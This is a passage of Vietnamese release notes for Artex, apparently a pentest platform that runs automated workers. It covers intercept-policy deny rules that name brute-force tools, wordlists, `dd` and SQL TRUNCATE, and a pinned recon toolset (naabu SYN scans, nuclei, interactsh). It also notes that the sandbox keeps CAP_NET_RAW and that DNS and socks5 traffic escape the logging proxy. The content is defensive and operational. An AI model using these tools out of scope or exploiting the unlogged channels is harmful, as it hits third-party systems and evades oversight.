10 rule được thu hẹp: 6 rule `[Policy]` (đổi mật khẩu OS/SQL/HTTP, OTP loop, wordlist, tool brute-force) và 4 rule mặc định (Delete-style paths, Bulk clear paths, Destructive commands với `dd`, SQL TRUNCATE). Chi tiết từng rule, lý do và đánh đổi: `docs/intercept-policy-rules.md`, mục "Migration v8".

- Migration chạy một lần khi khởi động (flag `intercept_rules_v8`). Rule nào đã được sửa tay trên UI thì giữ nguyên.
- Code: `db/policy_rules_v8.go`, `db/policy_rules.json`. Test: `TestInterceptRulesV8` (71 ca), cùng các test cũ `TestPolicyRulesBehaviour`, `TestBuiltinShutdownRulesV7`, `TestDeleteEndpointPathPattern`.

### Bộ công cụ recon trong image (12/2026)

**Bối cảnh.** Trước đây image chỉ có nmap, dnsutils, whois, netcat, curl, python3 và Chromium. Worker phải tự chế cách dò subdomain, port và HTTP, nên kết quả thiếu và tốn token. Nay image có sẵn bộ công cụ ProjectDiscovery, được ghim phiên bản và kiểm tra checksum. Skill `recon-toolbox` mô tả pipeline chuẩn cho worker.

| Công cụ | Phiên bản | Dùng để |
|---|---|---|
| subfinder | 2.17.0 | Liệt kê subdomain thụ động |
| dnsx | 1.3.1 | Resolve, lọc wildcard, PTR |
| alterx | 0.1.0 | Sinh hoán vị subdomain |
| naabu | 2.8.0 | Quét port (cần `libpcap0.8`, đã cài) |
| httpx | 1.13.1 | Probe HTTP: title, công nghệ, CDN/WAF |
| tlsx | 1.5.0 | Đọc SAN/CN/O= của chứng chỉ TLS |
| katana | 1.9.0 | Crawl |
| nuclei | 3.11.1 | Quét theo template (không kèm template) |
| interactsh-client | 1.4.1 | Kiểm tra out-of-band (OAST) |

**Cách kiểm chứng (stage `recon-tools` trong `Dockerfile`):**
- Tải file zip `linux_<arch>` và file checksums của đúng release trên GitHub, chỉ qua HTTPS (`--proto '=https' --tlsv1.2`).
- File zip phải có dòng khớp chính xác trong file checksums đã công bố, **và** dòng đó phải trùng với hash đã ghim sẵn trong `Dockerfile` (`/recon-tools.sha256`, đủ cả amd64 và arm64). Release bị upload lại với file khác thì build fail.
- 18 hash ghim đã được đối chiếu với digest SHA-256 mà GitHub API trả về cho từng asset: khớp toàn bộ.
- Stage này chạy trên `$BUILDPLATFORM`, nên build arm64 không phải giả lập QEMU khi tải.
- Ở stage cuối, build fail nếu binary nào thiếu thư viện (`ldd`) hoặc `-version` lỗi.
- **Nâng phiên bản:** sửa `ARG *_VERSION`, rồi thay 2 dòng hash (amd64, arm64) lấy từ file checksums của release mới.

**Không đưa vào:**
- `massdns`: release không có binary.
- `puredns`: release không có file checksums, và cũng cần massdns.
- Template nuclei: không có bản phát hành nào kiểm chứng được bằng checksum. Image đặt `DISABLE_NUCLEI_TEMPLATES_PUBLIC_DOWNLOAD=true` (biến có thật trong nuclei 3.11.1) để nuclei không tự tải template khi chạy. Người vận hành tự cung cấp thư mục template, ví dụ đặt trong `data/uploads/`, và worker chỉ định bằng `-t`.

**File đi kèm:**
- `/usr/share/recon/resolvers.txt`: 6 resolver công khai.
- `/usr/share/recon/wordlist-subdomains.txt`: khoảng 340 nhãn subdomain thông dụng, có thêm nhãn ngân hàng và UAT/staging. Bản gốc ở `skills/recon-toolbox/`.
- `httpx` là bản Go của ProjectDiscovery, không phải CLI `httpx` của Python (image không cài bản Python). Có thêm alias `pd-httpx`.

**Giới hạn cần biết:**
- Chỉ httpx tự đọc `HTTP(S)_PROXY`. katana và nuclei cần truyền `-proxy`.
- dnsx, naabu và tlsx chỉ nhận proxy socks5, nên đi thẳng ra ngoài. Traffic của chúng và mọi truy vấn DNS **không** được proxy ghi traffic lưu lại.
- naabu mặc định quét connect. Quét SYN (`-s s`) dùng `CAP_NET_RAW` mà sandbox giữ lại. Đã thử bằng UID task qua `artex-exec`: naabu báo `Running SYN scan with CAP_NET_RAW privileges` và tìm thấy port mở.
- Skill bắt buộc `-duc` để tắt kiểm tra cập nhật, giới hạn tốc độ (naabu `-rate 300`, httpx `-rl 50`, nuclei `-rl 20`), cấm tự update, và cấm quét chủ động ngoài scope hoặc IP của CDN/bên thứ ba.
- interactsh chỉ dùng server do người vận hành cấp (`INTERACTSH_SERVER`). Server công khai `oast.*` có thể bị chính sách cấm.
- Image lớn thêm khoảng 445 MB khi giải nén (nuclei chiếm 143 MB), tức khoảng 160 MB khi tải về (nén).

**Kiểm chứng trên image thật** (`docker build -t artex-local:agent-eff-test .`, amd64):
- Build pass. Cả 9 công cụ chạy `-version` ra đúng phiên bản ở bảng trên.
- Chạy bằng UID task qua `artex-exec`:
  - naabu quét SYN được;
  - httpx trả JSON có `title`, `tech`, `host_ip`;
  - nuclei không có template thì dừng với `no templates provided` và không tự tải template.
- Các lệnh `jq` trong skill (lọc wildcard, gom batch cho `insert_assets`) đã chạy thử với dữ liệu mẫu.

## 3. Ảnh hưởng vận hành (cần thông báo cho người dùng)

- **Cài mới:** lấy setup token trước khi mở `/setup`:
  - Docker: `docker compose logs artex | grep "setup token"` hoặc `docker compose exec artex cat /app/keys/setup.token`
  - Chạy binary: file `setup.token` nằm cạnh file thực thi.
  - Tự động hoá: đặt sẵn env `ARTEX_SETUP_TOKEN`.
- **Chạy dev (`next dev`)** từ origin khác `localhost:3000/5173`: set `ARTEX_CORS_ORIGINS=http://<host>:<port>`.
- Client/script bên ngoài từng gọi API bằng cookie hoặc `?token=` phải chuyển sang header `Authorization: Bearer <jwt>`.
- Đổi mật khẩu sẽ đăng xuất mọi phiên khác.

## 4. Kiểm thử đã chạy

- `go build ./...` và `go vet ./...`: pass. `npx tsc --noEmit`: pass. `node --test src/lib/*.test.mjs`: pass (7/7).
- `go test -p 1 ./...` với Postgres 16 tạm: không có test nào fail mới so với baseline của bản gốc.
  - Các failure còn lại đều có sẵn: lỗi đường dẫn/quyền file trên Windows (`evidence`, `finding_traffic`, `TestSkillRelPath`…), cùng `TestCompanyScopeAttribution` vốn phụ thuộc trạng thái DB và cũng fail trên bản gốc.
  - Các test kỳ vọng chuỗi tiếng Trung đã được cập nhật theo chuỗi tiếng Anh mới.
- Biome lint: số lỗi bằng bản gốc (83).
- Sau khi nâng thư viện: `go test` không có test nào fail mới. `TestMgmtAPI` fail một lần do Windows chưa xoá được thư mục tạm lúc dọn dẹp, cùng loại flaky với `TestTaskMetadataPatch…` ở baseline (test đó lần này pass). `tsc` pass, `next build` (static export) pass.
- Đã kiểm tra trên trình duyệt với bản build có nhúng UI (`-tags embedui`):
  - Trang Setup đòi setup token: token sai bị từ chối với thông báo tiếng Anh, token đúng thì vào được ứng dụng.
  - Các trang Dashboard, Logs, Settings không còn chữ Trung.
  - Header `X-Frame-Options: DENY` và `CSP frame-ancestors 'none'` có mặt.
